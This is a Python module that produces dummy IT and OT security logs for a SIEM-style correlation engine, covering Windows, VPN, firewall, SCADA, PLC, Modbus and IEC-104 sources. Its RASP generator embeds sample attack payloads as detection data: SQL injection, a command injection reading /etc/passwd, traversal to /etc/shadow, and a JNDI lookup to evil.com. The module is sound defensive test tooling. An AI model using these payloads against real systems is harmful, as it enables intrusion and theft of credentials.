"""
ONGC Cybersecurity Platform - Log Simulators
==============================================
Generates realistic dummy logs for both IT and OT environments.
Each simulator produces normalized log events that feed into the
correlation engine.

IT Sources: Windows Events, Active Directory, VPN, Firewall,
            Linux Auth, Web Server, Database, RASP
OT Sources: SCADA, Historian, HMI, Engineering Workstation,
            PLC, IEC-104, Modbus, MMS, OT IDS
"""

import random
import uuid
from datetime import datetime, timedelta
from typing import List, Dict, Any, Optional
try:
    from faker import Faker
    fake = Faker()
except ImportError:
    class _FakeFallback:
        """Minimal fallback when faker is not installed."""
        def ipv4_public(self):
            return f"{random.randint(1,223)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
        def user_agent(self):
            agents = [
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0",
                "Mozilla/5.0 (X11; Linux x86_64) Firefox/121.0",
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) Safari/605.1.15",
            ]
            return random.choice(agents)
    fake = _FakeFallback()

# ═══════════════════════════════════════════════════════════════════
# Realistic Network Constants
# ═══════════════════════════════════════════════════════════════════

IT_SUBNETS = {
    "corporate": "10.10.",
    "dmz": "172.16.1.",
    "server": "10.20.",
    "vpn": "192.168.100.",
}

OT_SUBNETS = {
    "scada": "10.100.1.",
    "plc": "10.100.2.",
    "hmi": "10.100.3.",
    "engineering": "10.100.4.",
    "historian": "10.100.5.",
}

USERS = [
    "admin", "j.sharma", "r.patel", "s.kumar", "a.gupta",
    "v.reddy", "m.singh", "p.verma", "d.mehta", "n.joshi",
    "k.rao", "svc_scada", "svc_historian", "svc_backup",
    "ot_engineer1", "ot_engineer2", "control_room_op1",
]

IT_ASSETS = {
    "DC01": {"ip": "10.20.1.10", "type": "domain_controller", "zone": "IT"},
    "DC02": {"ip": "10.20.1.11", "type": "domain_controller", "zone": "IT"},
    "WEB-SRV01": {"ip": "172.16.1.20", "type": "web_server", "zone": "DMZ"},
    "WEB-SRV02": {"ip": "172.16.1.21", "type": "web_server", "zone": "DMZ"},
    "DB-SRV01": {"ip": "10.20.2.10", "type": "database_server", "zone": "IT"},
    "JUMP-SRV01": {"ip": "10.20.3.10", "type": "jump_server", "zone": "IT"},
    "VPN-GW01": {"ip": "10.10.1.1", "type": "vpn_gateway", "zone": "IT"},
    "FW-CORE": {"ip": "10.10.0.1", "type": "firewall", "zone": "IT"},
    "FW-OT": {"ip": "10.100.0.1", "type": "firewall", "zone": "OT"},
    "FILE-SRV01": {"ip": "10.20.4.10", "type": "server", "zone": "IT"},
    "MAIL-SRV01": {"ip": "10.20.5.10", "type": "server", "zone": "IT"},
    "WS-IT-001": {"ip": "10.10.5.101", "type": "workstation", "zone": "IT"},
    "WS-IT-002": {"ip": "10.10.5.102", "type": "workstation", "zone": "IT"},
}

OT_ASSETS = {
    "SCADA-SRV01": {"ip": "10.100.1.10", "type": "scada_server", "zone": "OT"},
    "SCADA-SRV02": {"ip": "10.100.1.11", "type": "scada_server", "zone": "OT"},
    "HIST-SRV01": {"ip": "10.100.5.10", "type": "historian", "zone": "OT"},
    "HMI-01": {"ip": "10.100.3.10", "type": "hmi", "zone": "OT"},
    "HMI-02": {"ip": "10.100.3.11", "type": "hmi", "zone": "OT"},
    "ENG-WS-01": {"ip": "10.100.4.10", "type": "engineering_workstation", "zone": "OT"},
    "ENG-WS-02": {"ip": "10.100.4.11", "type": "engineering_workstation", "zone": "OT"},
    "PLC-TURBINE-01": {"ip": "10.100.2.101", "type": "plc", "zone": "OT"},
    "PLC-TURBINE-02": {"ip": "10.100.2.102", "type": "plc", "zone": "OT"},
    "PLC-PUMP-01": {"ip": "10.100.2.103", "type": "plc", "zone": "OT"},
    "PLC-VALVE-01": {"ip": "10.100.2.104", "type": "plc", "zone": "OT"},
    "RTU-FIELD-01": {"ip": "10.100.2.201", "type": "rtu", "zone": "OT"},
    "RTU-FIELD-02": {"ip": "10.100.2.202", "type": "rtu", "zone": "OT"},
    "RELAY-01": {"ip": "10.100.2.150", "type": "relay", "zone": "OT"},
    "RELAY-02": {"ip": "10.100.2.151", "type": "relay", "zone": "OT"},
    "IED-01": {"ip": "10.100.2.160", "type": "ied", "zone": "OT"},
}

ALL_ASSETS = {**IT_ASSETS, **OT_ASSETS}


def _normalized_log(
    source: str,
    event_type: str,
    severity: str,
    message: str,
    username: str = None,
    asset: str = None,
    src_ip: str = None,
    dst_ip: str = None,
    device: str = None,
    timestamp: datetime = None,
    scenario_id: str = None,
    raw_log: dict = None,
) -> Dict[str, Any]:
    """Create a normalized log entry matching the unified schema."""
    return {
        "id": str(uuid.uuid4()),
        "timestamp": (timestamp or datetime.utcnow()).isoformat(),
        "source": source,
        "username": username,
        "asset": asset,
        "event_type": event_type,
        "severity": severity,
        "message": message,
        "src_ip": src_ip,
        "dst_ip": dst_ip,
        "device": device,
        "scenario_id": scenario_id,
        "raw_log": raw_log,
    }


# ═══════════════════════════════════════════════════════════════════
# IT Log Simulators
# ═══════════════════════════════════════════════════════════════════

def generate_windows_event(timestamp: datetime = None, username: str = None) -> Dict:
    """Generate a Windows Event Log entry."""
    username = username or random.choice(USERS)
    asset = random.choice(list(IT_ASSETS.keys()))
    event_types = [
        ("4624", "Logon Success", "info"),
        ("4625", "Logon Failure", "medium"),
        ("4634", "Logoff", "info"),
        ("4648", "Explicit Credential Logon", "medium"),
        ("4672", "Special Privileges Assigned", "high"),
        ("4688", "Process Created", "info"),
        ("4720", "User Account Created", "high"),
        ("4732", "Member Added to Security Group", "high"),
        ("4768", "Kerberos TGT Requested", "info"),
        ("4776", "NTLM Authentication", "info"),
        ("7045", "New Service Installed", "high"),
    ]
    event_id, desc, severity = random.choice(event_types)
    return _normalized_log(
        source="windows_event",
        event_type=f"EventID_{event_id}",
        severity=severity,
        message=f"Windows Event {event_id}: {desc} for user {username} on {asset}",
        username=username,
        asset=asset,
        src_ip=IT_ASSETS[asset]["ip"],
        dst_ip=IT_ASSETS.get(random.choice(list(IT_ASSETS.keys())), {}).get("ip"),
        device=asset,
        timestamp=timestamp,
    )


def generate_ad_log(timestamp: datetime = None, username: str = None) -> Dict:
    """Generate an Active Directory log entry."""
    username = username or random.choice(USERS)
    events = [
        ("ad_logon", "User logon to domain", "info"),
        ("ad_logon_failure", "Failed domain logon attempt", "medium"),
        ("ad_group_change", "Security group membership changed", "high"),
        ("ad_password_change", "Password changed", "medium"),
        ("ad_password_reset", "Password reset by admin", "high"),
        ("ad_account_lockout", "Account locked out", "medium"),
        ("ad_policy_change", "Group policy modified", "high"),
        ("ad_replication", "Directory replication event", "info"),
    ]
    event_type, desc, severity = random.choice(events)
    dc = random.choice(["DC01", "DC02"])
    return _normalized_log(
        source="active_directory",
        event_type=event_type,
        severity=severity,
        message=f"AD: {desc} - User: {username} via {dc}",
        username=username,
        asset=dc,
        src_ip=IT_ASSETS[dc]["ip"],
        dst_ip=IT_ASSETS[dc]["ip"],
        device=dc,
        timestamp=timestamp,
    )


def generate_vpn_log(timestamp: datetime = None, username: str = None) -> Dict:
    """Generate a VPN connection log entry."""
    username = username or random.choice(USERS)
    external_ip = fake.ipv4_public()
    events = [
        ("vpn_connect", "VPN connection established", "info"),
        ("vpn_disconnect", "VPN session terminated", "info"),
        ("vpn_auth_success", "VPN authentication successful", "info"),
        ("vpn_auth_failure", "VPN authentication failed", "medium"),
        ("vpn_mfa_success", "MFA verification passed", "info"),
        ("vpn_mfa_failure", "MFA verification failed", "high"),
        ("vpn_geo_anomaly", "VPN login from unusual location", "high"),
    ]
    event_type, desc, severity = random.choice(events)
    return _normalized_log(
        source="vpn",
        event_type=event_type,
        severity=severity,
        message=f"VPN: {desc} - User: {username} from {external_ip}",
        username=username,
        asset="VPN-GW01",
        src_ip=external_ip,
        dst_ip=IT_ASSETS["VPN-GW01"]["ip"],
        device="VPN-GW01",
        timestamp=timestamp,
    )


def generate_firewall_log(timestamp: datetime = None) -> Dict:
    """Generate a firewall log entry."""
    actions = [
        ("fw_allow", "Traffic allowed", "info"),
        ("fw_deny", "Traffic denied", "medium"),
        ("fw_drop", "Packet dropped", "medium"),
        ("fw_alert", "IDS/IPS alert triggered", "high"),
        ("fw_nat", "NAT translation", "info"),
        ("fw_zone_violation", "Cross-zone policy violation", "critical"),
    ]
    event_type, desc, severity = random.choice(actions)
    fw = random.choice(["FW-CORE", "FW-OT"])
    src_asset = random.choice(list(ALL_ASSETS.keys()))
    dst_asset = random.choice(list(ALL_ASSETS.keys()))
    return _normalized_log(
        source="firewall",
        event_type=event_type,
        severity=severity,
        message=f"Firewall {fw}: {desc} - {src_asset} -> {dst_asset}",
        asset=fw,
        src_ip=ALL_ASSETS[src_asset]["ip"],
        dst_ip=ALL_ASSETS[dst_asset]["ip"],
        device=fw,
        timestamp=timestamp,
    )


def generate_linux_auth_log(timestamp: datetime = None, username: str = None) -> Dict:
    """Generate a Linux authentication log entry."""
    username = username or random.choice(USERS)
    events = [
        ("ssh_login_success", "SSH login successful", "info"),
        ("ssh_login_failure", "SSH login failed", "medium"),
        ("sudo_success", "sudo command executed", "medium"),
        ("sudo_failure", "sudo authentication failed", "high"),
        ("ssh_bruteforce", "Multiple failed SSH attempts detected", "high"),
        ("user_added", "New user account created", "high"),
        ("passwd_change", "Password changed via passwd", "medium"),
    ]
    event_type, desc, severity = random.choice(events)
    server = random.choice(["JUMP-SRV01", "FILE-SRV01", "WEB-SRV01", "DB-SRV01"])
    return _normalized_log(
        source="linux_auth",
        event_type=event_type,
        severity=severity,
        message=f"Linux Auth: {desc} - User: {username} on {server}",
        username=username,
        asset=server,
        src_ip=IT_ASSETS.get(random.choice(list(IT_ASSETS.keys())), {}).get("ip"),
        dst_ip=IT_ASSETS[server]["ip"],
        device=server,
        timestamp=timestamp,
    )


def generate_web_server_log(timestamp: datetime = None) -> Dict:
    """Generate a web server (Apache/Nginx) log entry."""
    paths = [
        "/api/v1/login", "/api/v1/users", "/api/v1/data", "/admin",
        "/api/v1/reports", "/dashboard", "/api/v1/assets",
        "/.env", "/wp-admin", "/phpmyadmin",
    ]
    methods = ["GET", "POST", "PUT", "DELETE"]
    status_codes = [200, 201, 301, 400, 401, 403, 404, 500]
    path = random.choice(paths)
    status = random.choice(status_codes)
    severity = "info" if status < 400 else ("medium" if status < 500 else "high")
    server = random.choice(["WEB-SRV01", "WEB-SRV02"])
    return _normalized_log(
        source="web_server",
        event_type=f"http_{status}",
        severity=severity,
        message=f"HTTP {random.choice(methods)} {path} -> {status} on {server}",
        asset=server,
        src_ip=fake.ipv4_public(),
        dst_ip=IT_ASSETS[server]["ip"],
        device=server,
        timestamp=timestamp,
    )


def generate_database_log(timestamp: datetime = None, username: str = None) -> Dict:
    """Generate a database audit log entry."""
    username = username or random.choice(USERS)
    events = [
        ("db_login_success", "Database login successful", "info"),
        ("db_login_failure", "Database login failed", "medium"),
        ("db_query", "SQL query executed", "info"),
        ("db_schema_change", "Database schema modified", "high"),
        ("db_privilege_grant", "Database privileges granted", "high"),
        ("db_bulk_export", "Large data export detected", "high"),
        ("db_backup", "Database backup initiated", "info"),
    ]
    event_type, desc, severity = random.choice(events)
    return _normalized_log(
        source="database",
        event_type=event_type,
        severity=severity,
        message=f"Database: {desc} - User: {username} on DB-SRV01",
        username=username,
        asset="DB-SRV01",
        src_ip=IT_ASSETS.get(random.choice(list(IT_ASSETS.keys())), {}).get("ip"),
        dst_ip=IT_ASSETS["DB-SRV01"]["ip"],
        device="DB-SRV01",
        timestamp=timestamp,
    )


def generate_rasp_log(timestamp: datetime = None) -> Dict:
    """Generate a RASP detection log entry."""
    attacks = [
        ("sql_injection", "SQL injection attempt detected", "critical",
         "' OR 1=1 --"),
        ("command_injection", "Command injection attempt detected", "critical",
         "; cat /etc/passwd"),
        ("path_traversal", "Path traversal attempt detected", "high",
         "../../etc/shadow"),
        ("deserialization", "Unsafe deserialization detected", "high",
         "rO0ABXNyABFqYXZhLmxhbmcuUnVudGltZQ=="),
        ("rce", "Remote code execution attempt", "critical",
         "${jndi:ldap://evil.com/exploit}"),
        ("unauthorized_api", "Unauthorized API access attempt", "high",
         "Access to /admin/config without auth"),
    ]
    attack_type, desc, severity, payload = random.choice(attacks)
    return _normalized_log(
        source="rasp",
        event_type=f"rasp_{attack_type}",
        severity=severity,
        message=f"RASP: {desc} - Payload: {payload}",
        asset=random.choice(["WEB-SRV01", "WEB-SRV02"]),
        src_ip=fake.ipv4_public(),
        dst_ip=IT_ASSETS["WEB-SRV01"]["ip"],
        device="WEB-SRV01",
        timestamp=timestamp,
        raw_log={"attack_type": attack_type, "payload": payload, "blocked": True},
    )


# ═══════════════════════════════════════════════════════════════════
# OT Log Simulators
# ═══════════════════════════════════════════════════════════════════

def generate_scada_log(timestamp: datetime = None, username: str = None) -> Dict:
    """Generate a SCADA system log entry."""
    username = username or random.choice(["svc_scada", "control_room_op1", "ot_engineer1"])
    events = [
        ("scada_read", "SCADA data point read", "info"),
        ("scada_write", "SCADA setpoint change", "high"),
        ("scada_alarm", "SCADA alarm triggered", "high"),
        ("scada_ack_alarm", "SCADA alarm acknowledged", "info"),
        ("scada_config_change", "SCADA configuration modified", "critical"),
        ("scada_comm_loss", "Communication loss with field device", "high"),
        ("scada_login", "SCADA system login", "info"),
        ("scada_unauthorized", "Unauthorized SCADA access attempt", "critical"),
    ]
    event_type, desc, severity = random.choice(events)
    server = random.choice(["SCADA-SRV01", "SCADA-SRV02"])
    return _normalized_log(
        source="scada",
        event_type=event_type,
        severity=severity,
        message=f"SCADA: {desc} by {username} on {server}",
        username=username,
        asset=server,
        src_ip=OT_ASSETS[server]["ip"],
        dst_ip=random.choice([OT_ASSETS[a]["ip"] for a in OT_ASSETS]),
        device=server,
        timestamp=timestamp,
    )


def generate_historian_log(timestamp: datetime = None) -> Dict:
    """Generate a process historian log entry."""
    tags = [
        "TURBINE_01_RPM", "TURBINE_01_TEMP", "PUMP_01_PRESSURE",
        "VALVE_01_POSITION", "FLOW_RATE_MAIN", "TANK_LEVEL_01",
        "COMPRESSOR_01_STATUS", "SEPARATOR_PRESSURE",
    ]
    events = [
        ("historian_write", f"Data point recorded: {random.choice(tags)} = {random.uniform(0, 100):.2f}", "info"),
        ("historian_query", "Historical data query executed", "info"),
        ("historian_config", "Historian configuration changed", "high"),
        ("historian_backup", "Historian backup completed", "info"),
        ("historian_anomaly", f"Anomalous value detected: {random.choice(tags)}", "high"),
    ]
    event_type, desc, severity = random.choice(events)
    return _normalized_log(
        source="historian",
        event_type=event_type,
        severity=severity,
        message=f"Historian: {desc}",
        username="svc_historian",
        asset="HIST-SRV01",
        src_ip=OT_ASSETS["HIST-SRV01"]["ip"],
        dst_ip=OT_ASSETS["HIST-SRV01"]["ip"],
        device="HIST-SRV01",
        timestamp=timestamp,
    )


def generate_hmi_log(timestamp: datetime = None, username: str = None) -> Dict:
    """Generate an HMI (Human Machine Interface) log entry."""
    username = username or random.choice(["control_room_op1", "ot_engineer1", "ot_engineer2"])
    events = [
        ("hmi_login", "HMI operator login", "info"),
        ("hmi_logout", "HMI operator logout", "info"),
        ("hmi_setpoint_change", "Operator changed setpoint via HMI", "high"),
        ("hmi_alarm_view", "Operator viewed alarm summary", "info"),
        ("hmi_mode_change", "Operating mode changed via HMI", "critical"),
        ("hmi_display_change", "HMI display configuration modified", "medium"),
    ]
    event_type, desc, severity = random.choice(events)
    hmi = random.choice(["HMI-01", "HMI-02"])
    return _normalized_log(
        source="hmi",
        event_type=event_type,
        severity=severity,
        message=f"HMI: {desc} - Operator: {username} on {hmi}",
        username=username,
        asset=hmi,
        src_ip=OT_ASSETS[hmi]["ip"],
        dst_ip=OT_ASSETS["SCADA-SRV01"]["ip"],
        device=hmi,
        timestamp=timestamp,
    )


def generate_engineering_ws_log(timestamp: datetime = None, username: str = None) -> Dict:
    """Generate an Engineering Workstation log entry."""
    username = username or random.choice(["ot_engineer1", "ot_engineer2"])
    events = [
        ("ews_login", "Engineering workstation login", "info"),
        ("ews_project_open", "PLC project file opened", "medium"),
        ("ews_project_upload", "PLC program uploaded to controller", "critical"),
        ("ews_project_download", "PLC program downloaded from controller", "high"),
        ("ews_config_change", "Engineering tool configuration changed", "high"),
        ("ews_firmware_update", "Firmware update initiated", "critical"),
        ("ews_usb_detected", "USB device connected to engineering workstation", "high"),
    ]
    event_type, desc, severity = random.choice(events)
    ws = random.choice(["ENG-WS-01", "ENG-WS-02"])
    return _normalized_log(
        source="engineering_workstation",
        event_type=event_type,
        severity=severity,
        message=f"Eng WS: {desc} - Engineer: {username} on {ws}",
        username=username,
        asset=ws,
        src_ip=OT_ASSETS[ws]["ip"],
        dst_ip=random.choice([OT_ASSETS[a]["ip"] for a in OT_ASSETS if "PLC" in a]),
        device=ws,
        timestamp=timestamp,
    )


def generate_plc_event(timestamp: datetime = None) -> Dict:
    """Generate a PLC (Programmable Logic Controller) event."""
    plcs = [k for k in OT_ASSETS if "PLC" in k]
    plc = random.choice(plcs)
    events = [
        ("plc_mode_change", "PLC mode changed (RUN/PROGRAM/STOP)", "critical"),
        ("plc_program_change", "PLC program modified", "critical"),
        ("plc_firmware_change", "PLC firmware updated", "critical"),
        ("plc_comm_error", "PLC communication error", "high"),
        ("plc_diagnostic", "PLC diagnostic event", "info"),
        ("plc_io_change", "PLC I/O configuration changed", "high"),
        ("plc_restart", "PLC restarted", "high"),
        ("plc_auth_failure", "PLC authentication failure", "critical"),
    ]
    event_type, desc, severity = random.choice(events)
    return _normalized_log(
        source="plc",
        event_type=event_type,
        severity=severity,
        message=f"PLC: {desc} on {plc}",
        asset=plc,
        src_ip=OT_ASSETS.get("ENG-WS-01", {}).get("ip"),
        dst_ip=OT_ASSETS[plc]["ip"],
        device=plc,
        timestamp=timestamp,
    )


def generate_iec104_log(timestamp: datetime = None) -> Dict:
    """Generate an IEC 60870-5-104 protocol log entry."""
    events = [
        ("iec104_interrogation", "General interrogation command", "info"),
        ("iec104_single_command", "Single point command issued", "medium"),
        ("iec104_double_command", "Double point command issued", "medium"),
        ("iec104_setpoint", "Setpoint command transmitted", "high"),
        ("iec104_clock_sync", "Clock synchronization command", "info"),
        ("iec104_file_transfer", "File transfer via IEC-104", "high"),
        ("iec104_unauthorized_cmd", "Unauthorized IEC-104 command detected", "critical"),
    ]
    event_type, desc, severity = random.choice(events)
    rtu = random.choice(["RTU-FIELD-01", "RTU-FIELD-02"])
    return _normalized_log(
        source="iec104",
        event_type=event_type,
        severity=severity,
        message=f"IEC-104: {desc} to {rtu}",
        asset=rtu,
        src_ip=OT_ASSETS["SCADA-SRV01"]["ip"],
        dst_ip=OT_ASSETS[rtu]["ip"],
        device=rtu,
        timestamp=timestamp,
    )


def generate_modbus_log(timestamp: datetime = None) -> Dict:
    """Generate a Modbus TCP protocol log entry."""
    events = [
        ("modbus_read_coils", "Read Coils (FC01)", "info"),
        ("modbus_read_holding", "Read Holding Registers (FC03)", "info"),
        ("modbus_write_single", "Write Single Register (FC06)", "medium"),
        ("modbus_write_multiple", "Write Multiple Registers (FC16)", "high"),
        ("modbus_force_coil", "Force Single Coil (FC05)", "high"),
        ("modbus_exception", "Modbus exception response", "medium"),
        ("modbus_unauthorized", "Unauthorized Modbus write detected", "critical"),
    ]
    event_type, desc, severity = random.choice(events)
    plc = random.choice([k for k in OT_ASSETS if "PLC" in k])
    return _normalized_log(
        source="modbus",
        event_type=event_type,
        severity=severity,
        message=f"Modbus: {desc} on {plc}",
        asset=plc,
        src_ip=OT_ASSETS["SCADA-SRV01"]["ip"],
        dst_ip=OT_ASSETS[plc]["ip"],
        device=plc,
        timestamp=timestamp,
    )


def generate_mms_log(timestamp: datetime = None) -> Dict:
    """Generate a Manufacturing Message Specification (MMS/IEC 61850) log entry."""
    events = [
        ("mms_read", "MMS read request", "info"),
        ("mms_write", "MMS write request", "high"),
        ("mms_config_download", "MMS configuration download", "high"),
        ("mms_config_upload", "MMS configuration upload to IED", "critical"),
        ("mms_goose", "GOOSE message published", "info"),
        ("mms_report", "MMS report received", "info"),
        ("mms_setting_change", "Protection relay setting changed via MMS", "critical"),
    ]
    event_type, desc, severity = random.choice(events)
    target = random.choice(["RELAY-01", "RELAY-02", "IED-01"])
    return _normalized_log(
        source="mms",
        event_type=event_type,
        severity=severity,
        message=f"MMS: {desc} on {target}",
        asset=target,
        src_ip=OT_ASSETS["ENG-WS-01"]["ip"],
        dst_ip=OT_ASSETS[target]["ip"],
        device=target,
        timestamp=timestamp,
    )


def generate_ot_ids_alert(timestamp: datetime = None) -> Dict:
    """Generate an OT IDS/IPS alert."""
    alerts = [
        ("ot_ids_scan", "Network scan detected in OT zone", "high"),
        ("ot_ids_anomaly", "Anomalous traffic pattern in OT network", "high"),
        ("ot_ids_policy_violation", "IT-to-OT policy violation detected", "critical"),
        ("ot_ids_malware", "Known malware signature detected in OT zone", "critical"),
        ("ot_ids_protocol_anomaly", "Industrial protocol anomaly detected", "high"),
        ("ot_ids_unauthorized_device", "Unauthorized device detected in OT network", "critical"),
    ]
    event_type, desc, severity = random.choice(alerts)
    return _normalized_log(
        source="ot_ids",
        event_type=event_type,
        severity=severity,
        message=f"OT IDS: {desc}",
        asset="FW-OT",
        src_ip=random.choice([ALL_ASSETS[a]["ip"] for a in ALL_ASSETS]),
        dst_ip=random.choice([OT_ASSETS[a]["ip"] for a in OT_ASSETS]),
        device="FW-OT",
        timestamp=timestamp,
    )


# ═══════════════════════════════════════════════════════════════════
# Random Log Generator
# ═══════════════════════════════════════════════════════════════════

ALL_GENERATORS = [
    generate_windows_event,
    generate_ad_log,
    generate_vpn_log,
    generate_firewall_log,
    generate_linux_auth_log,
    generate_web_server_log,
    generate_database_log,
    generate_rasp_log,
    generate_scada_log,
    generate_historian_log,
    generate_hmi_log,
    generate_engineering_ws_log,
    generate_plc_event,
    generate_iec104_log,
    generate_modbus_log,
    generate_mms_log,
    generate_ot_ids_alert,
]


def generate_random_log(timestamp: datetime = None) -> Dict:
    """Generate a single random log from any source."""
    generator = random.choice(ALL_GENERATORS)
    return generator(timestamp=timestamp)


def generate_batch_logs(count: int = 100, time_range_hours: int = 24) -> List[Dict]:
    """Generate a batch of random logs spread across a time range."""
    now = datetime.utcnow()
    logs = []
    for _ in range(count):
        offset = random.uniform(0, time_range_hours * 3600)
        ts = now - timedelta(seconds=offset)
        logs.append(generate_random_log(timestamp=ts))
    logs.sort(key=lambda x: x["timestamp"])
    return logs
